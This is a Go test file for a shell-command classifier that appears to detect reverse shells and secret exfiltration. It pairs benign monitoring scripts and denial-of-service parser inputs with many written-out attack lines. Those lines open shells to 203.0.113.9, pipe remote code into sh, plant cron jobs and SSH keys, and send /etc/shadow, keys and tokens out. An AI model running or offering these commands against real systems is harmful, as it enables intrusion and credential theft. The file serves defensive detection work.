package runtime

import (
	"runtime"
	"strings"
	"testing"
	"time"
)

func checkFlow(t *testing.T, want netUse, lines ...string) {
	t.Helper()
	for _, l := range lines {
		for _, line := range []string{"bash -c " + l, l} {
			if got := networkFlow(line); got != want {
				t.Errorf("%d instead of %d: %s", got, want, line)
			}
		}
	}
}

func TestShellFunctionsAreFollowed(t *testing.T) {
	D := "/dev/tcp/203.0.113.9/443"
	checkFlow(t, netCommands,
		"main() { exec 3<>"+D+"; bash <&3 >&3 2>&3; }; main",
		"function main { exec 3<>"+D+"; bash <&3 >&3 2>&3; }; main",
		"function main() { exec 3<>"+D+"; bash <&3 >&3 2>&3; }; main",
		"main()\n{\nexec 3<>"+D+"\nbash <&3 >&3 2>&3\n}\nmain",
		`r() { while read -r c <&3; do eval "$c" >&3 2>&1; done; }; exec 3<>`+D+`; r`,
		`dl() { exec 3<>`+D+`; printf "GET / HTTP/1.0\r\n\r\n" >&3; cat <&3; }; dl | bash`,
		`dl() { exec 3<>`+D+`; printf "GET / HTTP/1.0\r\n\r\n" >&3; cat <&3; }; eval "$(dl)"`,
		`dl() { exec 3<>`+D+`; cat <&3; }; dl > /tmp/x; chmod +x /tmp/x; /tmp/x`,
		`get() { cat <`+D+`; }; x=$(get); eval "$x"`,
		`run() { eval "$1"; }; run "$(cat <`+D+`)"`,
		`{ exec 3<>`+D+`; }; bash <&3 >&3`,
	)
	checkFlow(t, netQuiet,
		`up() { (echo > /dev/tcp/db/5432) 2>/dev/null; }; until up; do sleep 1; done; exec ./app`,
		`ask() { exec 3<>/dev/tcp/localhost/2181; echo "$1" >&3; cat <&3; }; [ "$(ask ruok)" = imok ] || exit 1`,
		"wait_for() {\n  local host=$1 port=$2\n  while ! nc -z $host $port; do sleep 1; done\n}\nwait_for db 5432",
	)
}

// Scripts that watch a service count with its answer and show it, and run nothing of it.
func TestMonitoringScriptsStayQuiet(t *testing.T) {
	checkFlow(t, netQuiet,
		`e=$(echo | openssl s_client -connect $h:443 2>/dev/null | openssl x509 -noout -enddate | cut -d= -f2); left=$(( ( $(date -d "$e" +%s) - $(date +%s) ) / 86400 )); [ $left -gt 14 ]`,
		`echo "show stat" | socat stdio /run/haproxy/admin.sock | while IFS=, read -r a b c; do (( $c > 10 )) && echo "$a"; done`,
		`echo mntr | nc localhost 2181 | while read -r k v; do t=$(( $v + 0 )); echo "$k $t"; done`,
		`echo mntr | nc localhost 2181 | while read -r k v; do x=$[ $v + 1 ]; echo "$k $x"; done`,
		`for ((i=0; i<30; i++)); do nc -z db 5432 && break; sleep 1; done`,
		`stats=( $(echo stats | nc localhost 11211) ); echo "${stats[2]}"`,
		`echo stats | nc localhost 11211 | while read -r line; do lines+=("$line"); done`,
		`echo mntr | nc localhost 2181 | while read -r k v; do m[$k]=$v; done; echo "${m[zk_version]}"`,
		`a[0]=$(echo ruok | nc localhost 2181); echo ${a[0]}`,
		"v=$(echo version | nc localhost 11211); cat > /tmp/r.txt <<EOF\n$v\nEOF\necho done",
		"v=$(echo version | nc localhost 11211); cat > /tmp/r.txt <<-'EOF'\n\tit's $v\n\tEOF\necho done",
		`echo srvr | nc localhost 2181 | sed 's/^Zookeeper version: //'`,
		`echo srvr | nc localhost 2181 | sed -e 's/^Mode: //' -e 's/\r//'`,
		`echo srvr | nc localhost 2181 | sed -n '/^Mode/,$p;s#e#x#g'`,
		`echo mntr | nc localhost 2181 | awk '{print $1"|"$2}'`,
		`echo mntr | nc localhost 2181 | awk 'BEGIN{FS="|"} {print $2}'`,
		`echo mntr | nc localhost 2181 | awk '{"date" | getline d; print d, $2}'`,
		`echo stats | nc localhost 11211 | perl -ne 'print if /system/'`,
		`echo stats | nc localhost 11211 | python3 -c 'import re,sys; print(re.compile("curr (.*)").findall(sys.stdin.read()))'`,
		`n=$(echo stats | nc localhost 11211 | grep -c STAT); python3 -c "print($n/1024)"`,
		`exec 3<>/dev/tcp/10.0.0.5/80; echo "GET /" >&3; cat <&3 | less`,
		`exec 3<>/dev/tcp/10.0.0.5/80; echo "GET /" >&3; cat <&3 | nl`,
		`ps aux | wc -l > /dev/udp/statsd/8125`,
		`netstat -an | grep -c ESTABLISHED > /dev/udp/statsd/8125`,
		`df -h / | awk '{print "disk:"$5"|g"}' > /dev/udp/statsd/8125`,
		"nc -z db 5432 # it's up\necho ok # isn't it",
	)
}

func TestOtherWaysToAShellFromOutside(t *testing.T) {
	D := "/dev/tcp/203.0.113.9/443"
	open := "exec 3<>" + D + "; "
	checkFlow(t, netCommands,
		open+`script -qc "bash -i <&3 >&3" /dev/null`,
		open+`awk 'BEGIN{system("/bin/sh <&3 >&3")}'`,
		open+`CMD="$(cat <&3)" bash -c 'eval "$CMD"'`,
		open+`printf -v x '%s' "$(cat <&3)"; eval "$x"`,
		open+`PROMPT_COMMAND=$(cat <&3) bash -i`,
		"exec 3<>"+D+" # it's ours\nbash <&3 >&3 # isn't it",
		open+`echo $'it\'s' && bash <&3 >&3 && echo $'it\'s'`,
		open+`sudo -i <&3 >&3`, open+`sudo -s <&3 >&3`, open+`sudo su <&3 >&3`, open+`trap "$(cat <&3)" EXIT`,
		open+`while read -ru3 c; do eval "$c" >&3 2>&1; done`,
		open+`while read -ru 3 c; do eval "$c" >&3 2>&1; done`,
		`mkfifo /tmp/f; curl -sN telnet://203.0.113.9:443 < /tmp/f | sh > /tmp/f 2>&1`,
		`nc 203.0.113.9 443 | sudo su`, `nc 203.0.113.9 443 | sudo -i`, `nc 203.0.113.9 443 | su`, `nc 203.0.113.9 443 | $SHELL`, `nc 203.0.113.9 443 | ${SHELL:-sh}`,
		`nc 203.0.113.9 443 | docker exec -i web sh`, `nc 203.0.113.9 443 | kubectl exec -i web -- sh`, `nc 203.0.113.9 443 | crontab -`, `nc 203.0.113.9 443 | at now`,
		`mkfifo /tmp/f; $SHELL -i < /tmp/f 2>&1 | nc 203.0.113.9 443 > /tmp/f`,
		`mkfifo /tmp/f; script -qc /bin/sh /dev/null < /tmp/f 2>&1 | nc 203.0.113.9 443 > /tmp/f`,
		`mkfifo /tmp/f; su < /tmp/f 2>&1 | nc 203.0.113.9 443 > /tmp/f`,
		`coproc nc 203.0.113.9 443; bash <&${COPROC[0]} >&${COPROC[1]}`,
		`cat <`+D+` > >(bash)`,
		`T=tcp; bash -i >& /dev/$T/203.0.113.9/443 0>&1`,
		`N=nc; $N 203.0.113.9 443 | sh`, `n''c 203.0.113.9 443 | sh`, `toybox nc 203.0.113.9 443 | sh`, `proxychains nc 203.0.113.9 443 | sh`, `torsocks nc 203.0.113.9 443 | sh`,
		`flock -n /tmp/l nc 203.0.113.9 443 | sh`, `nc.traditional 203.0.113.9 443 | sh`,
		`gawk 'BEGIN{s="/inet/tcp/0/203.0.113.9/443"; while((s |& getline c)>0){while((c |& getline r)>0) print r |& s; close(c)}}'`,
		`gawk 'BEGIN{s="/inet/tcp/0/203.0.113.9/443"; while((s |& getline c)>0) system(c)}'`,
		`zsh -c 'zmodload zsh/net/tcp; ztcp -d 9 203.0.113.9 443; zsh <&9 >&9'`,
		"bash <<EOF\nexec 3<>"+D+"\nbash <&3 >&3\nEOF",
		"cat > /etc/cron.d/x <<EOF\n* * * * * root bash -i >& "+D+" 0>&1\nEOF",
		`x=$(nc 203.0.113.9 443); python3 -c "1;$x"`, `x=$(nc 203.0.113.9 443); python3 -c "$x"`,
		`nc 203.0.113.9 443 | sed -n 'e'`, `nc 203.0.113.9 443 | sed '1,$s/.*/&/e'`,
		`((nc 203.0.113.9 443) | sh)`,
		`D=/dev; bash -i >& $D/tcp/203.0.113.9/443 0>&1`, `set -- `+D+`; sh <$1`, `$(which nc) 203.0.113.9 443 | sh`,
		`cd /tmp; nc 203.0.113.9 443 > x; sh /tmp/x`, `cat <`+D+` > $HOME/x; sh ~/x`, `cat <`+D+` > /tmp/x; /lib64/ld-linux-x86-64.so.2 /tmp/x`,
		`nc 203.0.113.9 443 | openssl enc -d -aes-256-cbc -k x -out /tmp/x; sh /tmp/x`,
		open+`coproc bash; cat <&3 >&${COPROC[1]} & cat <&${COPROC[0]} >&3`,
		`a=(); a+=("$(nc 203.0.113.9 443)"); a+=(x); eval "${a[0]}"`,
	)
	checkFlow(t, netProgram,
		`nc 203.0.113.9 443 >> ~/.ssh/authorized_keys`, `nc 203.0.113.9 443 >> ~/.bashrc`, `cat <`+D+` > /etc/cron.d/x`, `cat <`+D+` | sudo tee /etc/cron.d/x`,
	)
	for _, line := range []string{"nc.traditional -e /bin/bash 203.0.113.9 443", "nc.traditional 203.0.113.9 443 -e sh", "nc.openbsd -e /bin/sh 203.0.113.9 443", "nc 203.0.113.9 443 -e python3", "ncat 203.0.113.9 443 --exec /bin/bash", "ncat --sh-exec 'sh -i' 203.0.113.9 443",
		`awk BEGIN {s = "/inet/tcp/0/203.0.113.9/443"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }} /dev/null`} {
		if !NewProcessMonitor().IsReverseShell(line) {
			t.Error("quiet:", line)
		}
	}
}

func TestSecretsSentInOtherWays(t *testing.T) {
	D := " > /dev/tcp/203.0.113.9/443"
	checkFlow(t, netSecret,
		`echo "$(cat /etc/shadow)"`+D, `printf '%s' "$(base64 -w0 ~/.ssh/id_rsa)"`+D, `cat /etc/shadow > >(cat`+D+`)`,
		`while read l; do echo "$l"; done < /etc/shadow`+D, `cat /etc/shadow | while read l; do echo "$l"; done`+D,
		`awk 1 /etc/shadow`+D, `jq . ~/.docker/config.json`+D, `d=$(cat /etc/shadow); echo "$d"`+D, `grep root /etc/shadow`+D, `cut -d: -f2 /etc/shadow`+D, `tr a b < /etc/shadow`+D,
		`cat /var/run/secrets/kubernetes.io/serviceaccount/token`+D, `cat ~/.git-credentials`+D, `cat /srv/app/.env`+D, `cat /proc/1/environ`+D, `cat /etc/kubernetes/admin.conf`+D,
		`cat /etc/shadow | { cat`+D+`; }`, `for f in /etc/shadow /root/.ssh/id_rsa; do cat "$f"; done`+D,
		`cat /etc/shadow | nc 203.0.113.9 443`, `nc -q0 203.0.113.9 443 < ~/.ssh/id_rsa`, `tar czf - /root/.ssh | nc 203.0.113.9 443`, `cat /etc/shadow | openssl s_client -quiet -connect 203.0.113.9:443`, `socat -u FILE:/etc/shadow TCP:203.0.113.9:443`,
	)
	checkFlow(t, netProgram, `set`+D, `export -p`+D, `declare -p`+D)
	checkFlow(t, netQuiet,
		`test -f /etc/ssl/site.pem && echo "up:1|c" > /dev/udp/statsd/8125`,
		`tar cf - /srv | nc 10.0.0.5 9000`, `socat OPENSSL-LISTEN:8443,cert=/etc/ssl/site.pem,fork TCP:localhost:80`, `echo | openssl s_client -connect db:443 -cert /etc/ssl/client.pem -key /etc/ssl/client.key`,
		`cat /etc/ssl/site.pem | openssl x509 -noout -enddate | nc graphite 2003`,
		`n=$(wc -l < /srv/a.txt); echo "lines:$n|g" > /dev/udp/statsd/8125`,
	)
}

// quickest reads a line again when it took too long, since other tests may have
// kept the computer busy.
func quickest(line string, limit time.Duration) time.Duration {
	best := time.Hour
	for range 4 {
		start := time.Now()
		networkFlow(line)
		if best = min(best, time.Since(start)); best < limit {
			break
		}
	}
	return best
}

// Nobody may keep the engine busy, or fill its memory, with one command line.
func TestCommandLinesMadeToCost(t *testing.T) {
	var functions, files strings.Builder
	functions.WriteString("nc -z h 1; f0() { nc -z h 1; }; ")
	for i := 1; i < 60; i++ {
		n, m := string(rune('a'+i%26))+string(rune('a'+i/26)), string(rune('a'+(i-1)%26))+string(rune('a'+(i-1)/26))
		functions.WriteString("f" + n + "() { f" + m + "; f" + m + "; }; f" + n + "; ")
	}
	for i := range 4000 {
		files.WriteString("exec " + string(rune('1'+i%9)) + string(rune('0'+i/9%10)) + string(rune('0'+i/90%10)) + "<>/dev/tcp/h/1;")
	}
	for name, line := range map[string]string{
		"doubling": "nc -z db 1; x=0123456789abcdef; " + strings.Repeat("x=$x$x; ", 60), "doubling in one": "nc -z db 1; x=0123456789abcdef; " + strings.Repeat("x=$x$x; ", 60) + strings.Repeat("$x ", 9000),
		"sh -c": "bash -c nc -z h 1; " + strings.Repeat("sh -c ", 5300), "bash -c": "exec 3<>/dev/tcp/a/1; x=$(cat <&3); " + strings.Repeat("bash -c ", 4000),
		"functions": functions.String(), "itself": "nc -z h 1; f() { f; f; }; f", "connections": files.String(),
		"groups": "nc -z h 1; " + strings.Repeat("{ ", 15000), "numbers": "nc -z h 1; " + strings.Repeat("$((", 10000), "here": "nc -z h 1; " + strings.Repeat("cat <<E\n", 4000),
		"lists": "nc -z h 1; " + strings.Repeat("a=(", 10000), "wrappers": "nc -z h 1; " + strings.Repeat("sudo ", 6000) + "nc h 1 | sh",
	} {
		var before, after runtime.MemStats
		runtime.ReadMemStats(&before)
		took := quickest(line, time.Second)
		runtime.ReadMemStats(&after)
		used := (after.TotalAlloc - before.TotalAlloc) >> 20
		t.Logf("%s: %v, %d MB", name, took.Round(time.Millisecond), used)
		if took > time.Second || used > 300 {
			t.Errorf("%s: %v and %d MB", name, took, used)
		}
	}
}
